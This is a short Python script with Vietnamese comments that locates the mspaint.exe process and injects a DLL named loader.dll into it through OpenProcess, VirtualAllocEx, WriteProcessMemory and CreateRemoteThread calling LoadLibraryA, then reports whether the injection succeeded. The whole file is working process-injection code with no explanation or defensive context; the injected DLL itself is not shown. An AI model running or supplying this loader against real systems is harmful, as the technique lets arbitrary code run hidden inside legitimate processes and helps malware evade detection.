import ctypes
import os
import sys
from ctypes import wintypes

TARGET_PROCESS = "mspaint.exe"
DLL_NAME = "loader.dll"

k32 = ctypes.windll.kernel32

# Định nghĩa các hằng số quyền hạn
PROCESS_ALL_ACCESS = 0x1F0FFF
MEM_COMMIT_RESERVE = 0x3000
PAGE_READWRITE = 0x04
TH32CS_SNAPPROCESS = 0x00000002

# Cấu trúc để tìm PID
class PROCESSENTRY32(ctypes.Structure):
    _fields_ = [("dwSize", wintypes.DWORD), ("cntUsage", wintypes.DWORD),
                ("th32ProcessID", wintypes.DWORD), ("th32DefaultHeapID", ctypes.c_void_p),
                ("th32ModuleID", wintypes.DWORD), ("cntThreads", wintypes.DWORD),
                ("th32ParentProcessID", wintypes.DWORD), ("pcPriClassBase", wintypes.LONG),
                ("dwFlags", wintypes.DWORD), ("szExeFile", ctypes.c_char * 260)]

# Khai báo kiểu dữ liệu 
k32.VirtualAllocEx.restype = ctypes.c_void_p
k32.GetModuleHandleA.restype = ctypes.c_void_p
k32.GetProcAddress.restype = ctypes.c_void_p
k32.GetProcAddress.argtypes = [ctypes.c_void_p, ctypes.c_char_p]
k32.WriteProcessMemory.argtypes = [wintypes.HANDLE, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p]
k32.CreateRemoteThread.argtypes = (wintypes.HANDLE, ctypes.c_void_p, ctypes.c_size_t,
                                   ctypes.c_void_p, ctypes.c_void_p, wintypes.DWORD, ctypes.c_void_p)

def get_pid(name):
    hSnap = k32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
    pe32 = PROCESSENTRY32()
    pe32.dwSize = ctypes.sizeof(PROCESSENTRY32)
    if not k32.Process32First(hSnap, ctypes.byref(pe32)): return None
    
    pid = None
    while True:
        if pe32.szExeFile.decode('utf-8').lower() == name.lower():
            pid = pe32.th32ProcessID
            break
        if not k32.Process32Next(hSnap, ctypes.byref(pe32)): break
    k32.CloseHandle(hSnap)
    return pid

if __name__ == "__main__":
    dll_path = os.path.abspath(DLL_NAME)
    dll_bytes = dll_path.encode('utf-8')

    print(f"[*] DLL: {dll_path}")
    print(f"[*] Dang tim PID cua {TARGET_PROCESS}...")
    
    pid = get_pid(TARGET_PROCESS)
    if not pid:
        print(f"[!] Khong tim thay {TARGET_PROCESS}. Hay mo no len truoc!")
        sys.exit(1)

    print(f"[*] Tim thay PID: {pid}")

    # 1. OpenProcess
    h_proc = k32.OpenProcess(PROCESS_ALL_ACCESS, False, pid)
    if not h_proc: sys.exit("[!] OpenProcess Failed. Chay Admin chua?")

    # 2. VirtualAllocEx
    arg_addr = k32.VirtualAllocEx(h_proc, 0, len(dll_bytes)+1, MEM_COMMIT_RESERVE, PAGE_READWRITE)
    
    # 3. WriteProcessMemory
    k32.WriteProcessMemory(h_proc, arg_addr, dll_bytes, len(dll_bytes)+1, 0)

    # 4. Get LoadLibraryA Address
    h_kernel32 = k32.GetModuleHandleA(b"kernel32.dll")
    h_loadlib = k32.GetProcAddress(h_kernel32, b"LoadLibraryA")

    # 5. CreateRemoteThread
    h_thread = k32.CreateRemoteThread(h_proc, None, 0, h_loadlib, arg_addr, 0, 0)

    if h_thread:
        print(f"[+] INJECTION THANH CONG! Thread Handle: {h_thread}")
        k32.CloseHandle(h_thread)
    else:
        print("[!] Injection that bai.")

    k32.CloseHandle(h_proc)